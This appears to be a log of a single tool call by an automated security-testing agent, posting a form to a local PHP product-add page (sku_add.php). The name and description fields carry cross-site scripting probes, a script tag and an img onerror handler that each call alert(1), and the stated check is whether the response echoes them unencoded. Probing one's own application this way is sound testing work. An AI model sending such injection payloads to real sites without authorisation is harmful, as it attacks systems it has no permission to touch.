# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查响应是否包含未编码的script标签或JS执行上下文","directly_call_identifier":"sku_add_xss_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"sku=xss_test\u0026name=\u003cscript\u003ealert(1)\u003c/script\u003e\u0026description=\u003cimg src=x onerror=alert(1)\u003e","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_add.php"},"next_movements":[]}
```

